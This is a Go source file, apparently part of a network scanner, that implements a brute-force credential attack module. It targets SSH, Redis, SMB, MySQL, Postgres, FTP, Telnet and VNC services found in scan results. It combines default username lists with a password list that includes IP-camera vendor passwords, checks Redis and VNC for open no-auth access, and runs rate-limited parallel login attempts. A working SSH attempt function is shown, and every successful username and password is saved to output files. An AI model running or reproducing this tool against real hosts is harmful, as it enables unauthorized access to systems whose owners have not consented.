package main

import (
	"encoding/json"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/crypto/ssh"
)

type BruteHit struct {
	Host     string `json:"host"`
	Port     int    `json:"port"`
	Service  string `json:"service"`
	Username string `json:"username"`
	Password string `json:"password"`
	Detail   string `json:"detail,omitempty"`
}

type bruteTask struct {
	r   Result
	svc string
}

type attemptStatus int

const (
	attemptFail attemptStatus = iota
	attemptSuccess
	attemptNetErr
)

type Cred struct {
	User string
	Pass string
}

var defaultBruteUsers = []string{
	"root", "admin", "administrator", "user", "guest", "ubuntu", "pi", "support", "default", "test",
}

var defaultBrutePasses = []string{
	"", "admin", "admin123", "password", "123456", "12345678", "123456789",
	"root", "toor", "ubuntu", "pi", "guest", "test", "1234", "12345",
	"000000", "888888", "666666", "P@ssw0rd", "Admin@123", "admin@123",
	"password123", "qwerty", "111111", "123123", "letmein", "welcome",
	"changeme", "default", "ezviz", "hikvision", "dahua",
}

func bruteServiceFor(r Result) string {
	svc := strings.ToLower(r.Service)
	switch svc {
	case "ssh", "redis", "smb", "mysql", "ftp", "telnet", "vnc":
		return svc
	case "postgresql", "postgres":
		return "postgres"
	}
	switch r.Port {
	case 22:
		return "ssh"
	case 6379:
		return "redis"
	case 445:
		return "smb"
	case 3306:
		return "mysql"
	case 5432:
		return "postgres"
	case 21:
		return "ftp"
	case 23:
		return "telnet"
	case 5900:
		return "vnc"
	}
	return ""
}

func loadCredList(spec string, defaults []string) []string {
	spec = strings.TrimSpace(spec)
	if spec == "" {
		return defaults
	}
	if st, err := os.Stat(spec); err == nil && !st.IsDir() {
		if lines, err := readLines(spec); err == nil {
			return lines
		}
	}
	var out []string
	for _, p := range strings.Split(spec, ",") {
		out = append(out, strings.TrimSpace(p))
	}
	return out
}

func runBrute(cfg *Config, results []Result, outdir string) []BruteHit {
	allowed := map[string]bool{}
	for _, s := range splitSpecs(cfg.BruteServices) {
		s = strings.ToLower(strings.TrimSpace(s))
		if s != "" {
			allowed[s] = true
		}
	}

	logf := func(format string, args ...any) {
		if !cfg.Silent {
			fmt.Printf("%s "+format+"\n", append([]any{cyan(cfg, "[*]")}, args...)...)
		}
	}

	var tasks []bruteTask
	for _, r := range results {
		svc := bruteServiceFor(r)
		if svc == "" || !allowed[svc] {
			continue
		}
		tasks = append(tasks, bruteTask{r: r, svc: svc})
	}
	if len(tasks) == 0 {
		logf("brute: khong co service nao phu hop")
		return nil
	}

	users := loadCredList(cfg.BruteUsers, defaultBruteUsers)
	passes := loadCredList(cfg.BrutePasses, defaultBrutePasses)
	var creds []Cred
	for _, u := range users {
		for _, p := range passes {
			creds = append(creds, Cred{User: u, Pass: p})
		}
	}
	if cfg.BruteMax > 0 && len(creds) > cfg.BruteMax {
		creds = creds[:cfg.BruteMax]
	}
	logf("brute: %d service | %d creds/service (users=%d passes=%d cap=%d) threads=%d rate=%d timeout=%s",
		len(tasks), len(creds), len(users), len(passes), cfg.BruteMax, cfg.BruteThreads, cfg.BruteRate, cfg.BruteTimeout)

	// precheck: service khong dat mat khau (redis/vnc)
	var active []bruteTask
	var hits []BruteHit
	var mu sync.Mutex
	for _, t := range tasks {
		if ok, detail := brutePrecheck(cfg, t.svc, t.r.Host, t.r.Port); ok {
			h := BruteHit{Host: t.r.Host, Port: t.r.Port, Service: t.svc, Detail: detail}
			hits = append(hits, h)
			if !cfg.Silent {
				fmt.Printf("%s %s %s:%d no-auth (%s)\n", yellow(cfg, "[!]"), t.svc, t.r.Host, t.r.Port, detail)
			}
			continue
		}
		active = append(active, t)
	}
	if len(active) == 0 || len(creds) == 0 {
		return writeBruteHits(cfg, outdir, hits)
	}

	type taskState struct {
		done    atomic.Bool
		dead    atomic.Bool
		netErrs atomic.Int32
	}
	states := make([]taskState, len(active))

	type bruteJob struct {
		taskIdx int
		cred    Cred
	}
	jobs := make(chan bruteJob, 256)

	var limiter <-chan time.Time
	if cfg.BruteRate > 0 {
		interval := time.Second / time.Duration(cfg.BruteRate)
		if interval < time.Nanosecond {
			interval = time.Nanosecond
		}
		tk := time.NewTicker(interval)
		defer tk.Stop()
		limiter = tk.C
	}

	workers := cfg.BruteThreads
	if workers < 1 {
		workers = 1
	}
	var wg sync.WaitGroup
	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := range jobs {
				st := &states[j.taskIdx]
				if st.done.Load() || st.dead.Load() {
					continue
				}
				if limiter != nil {
					<-limiter
				}
				t := active[j.taskIdx]
				status, detail := bruteAttempt(cfg, t.svc, t.r.Host, t.r.Port, j.cred.User, j.cred.Pass, cfg.BruteTimeout)
				switch status {
				case attemptSuccess:
					if st.done.CompareAndSwap(false, true) {
						h := BruteHit{
							Host: t.r.Host, Port: t.r.Port, Service: t.svc,
							Username: j.cred.User, Password: j.cred.Pass, Detail: detail,
						}
						mu.Lock()
						hits = append(hits, h)
						mu.Unlock()
						if !cfg.Silent {
							fmt.Printf("%s HIT %s %s:%d %s:%s (%s)\n",
								red(cfg, "[!]"), t.svc, t.r.Host, t.r.Port, j.cred.User, j.cred.Pass, detail)
						}
					}
				case attemptNetErr:
					if st.netErrs.Add(1) >= 3 {
						if st.dead.CompareAndSwap(false, true) && !cfg.Silent {
							fmt.Printf("%s brute %s %s:%d dung do loi ket noi\n", dim(cfg, "[*]"), t.svc, t.r.Host, t.r.Port)
						}
					}
					time.Sleep(150 * time.Millisecond)
				default:
					st.netErrs.Store(0)
				}
			}
		}()
	}

	for ti, t := range active {
		if !cfg.Silent {
			fmt.Printf("%s brute %s %s:%d ...\n", dim(cfg, "[*]"), t.svc, t.r.Host, t.r.Port)
		}
		for _, c := range creds {
			jobs <- bruteJob{taskIdx: ti, cred: c}
		}
	}
	close(jobs)
	wg.Wait()

	sort.Slice(hits, func(i, j int) bool {
		if hits[i].Host != hits[j].Host {
			return ipLess(hits[i].Host, hits[j].Host)
		}
		if hits[i].Port != hits[j].Port {
			return hits[i].Port < hits[j].Port
		}
		return hits[i].Username < hits[j].Username
	})
	return writeBruteHits(cfg, outdir, hits)
}

func writeBruteHits(cfg *Config, outdir string, hits []BruteHit) []BruteHit {
	if outdir == "" {
		return hits
	}
	if len(hits) == 0 {
		_ = os.WriteFile(filepath.Join(outdir, "brute_hits.txt"), []byte("khong co credential thanh cong\n"), 0644)
		if !cfg.Silent {
			fmt.Printf("%s brute xong: 0 hit\n", cyan(cfg, "[*]"))
		}
		return hits
	}
	var sb strings.Builder
	nf, err := os.Create(filepath.Join(outdir, "brute_hits.ndjson"))
	if err == nil {
		defer nf.Close()
	}
	enc := json.NewEncoder(nf)
	for _, h := range hits {
		line := fmt.Sprintf("%s %s:%d user=%q pass=%q %s\n", h.Service, h.Host, h.Port, h.Username, h.Password, h.Detail)
		sb.WriteString(line)
		if nf != nil {
			_ = enc.Encode(h)
		}
	}
	_ = os.WriteFile(filepath.Join(outdir, "brute_hits.txt"), []byte(sb.String()), 0644)
	if !cfg.Silent {
		fmt.Printf("%s brute xong: %d hit -> %s\n", cyan(cfg, "[*]"), len(hits), filepath.Join(outdir, "brute_hits.txt"))
	}
	return hits
}

func bruteAttempt(cfg *Config, svc, host string, port int, user, pass string, timeout time.Duration) (attemptStatus, string) {
	switch svc {
	case "ssh":
		return sshAttempt(host, port, user, pass, timeout)
	case "redis":
		return redisAttempt(host, port, user, pass, timeout)
	case "ftp":
		return ftpAttempt(host, port, user, pass, timeout)
	case "telnet":
		return telnetAttempt(host, port, user, pass, timeout)
	case "vnc":
		return vncAttempt(host, port, pass, timeout)
	case "mysql":
		return mysqlAttempt(host, port, user, pass, timeout)
	case "postgres":
		return postgresAttempt(host, port, user, pass, timeout)
	case "smb":
		return smbAttempt(host, port, user, pass, timeout)
	}
	return attemptFail, "unsupported"
}

func brutePrecheck(cfg *Config, svc, host string, port int) (bool, string) {
	switch svc {
	case "redis":
		ok, detail, _ := redisNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	case "vnc":
		ok, detail, _ := vncNoAuth(host, port, cfg.BruteTimeout)
		return ok, detail
	}
	return false, ""
}

func sshAttempt(host string, port int, user, pass string, timeout time.Duration) (attemptStatus, string) {
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	conn, err := net.DialTimeout("tcp", addr, timeout)
	if err != nil {
		return attemptNetErr, err.Error()
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout + 2*time.Second))
	sc := &ssh.ClientConfig{
		User:            user,
		Auth:            []ssh.AuthMethod{ssh.Password(pass)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         timeout,
	}
	cc, chans, reqs, err := ssh.NewClientConn(conn, addr, sc)
	if err != nil {
		es := strings.ToLower(err.Error())
		if strings.Contains(es, "unable to authenticate") ||
			strings.Contains(es, "no supported methods remain") ||
			strings.Contains(es, "authentication failed") {
			return attemptFail, ""
		}
		if strings.Contains(es, "handshake failed") {
			return attemptFail, err.Error()
		}
		return attemptNetErr, err.Error()
	}
	ssh.NewClient(cc, chans, reqs).Close()
	return attemptSuccess, "password accepted"
}
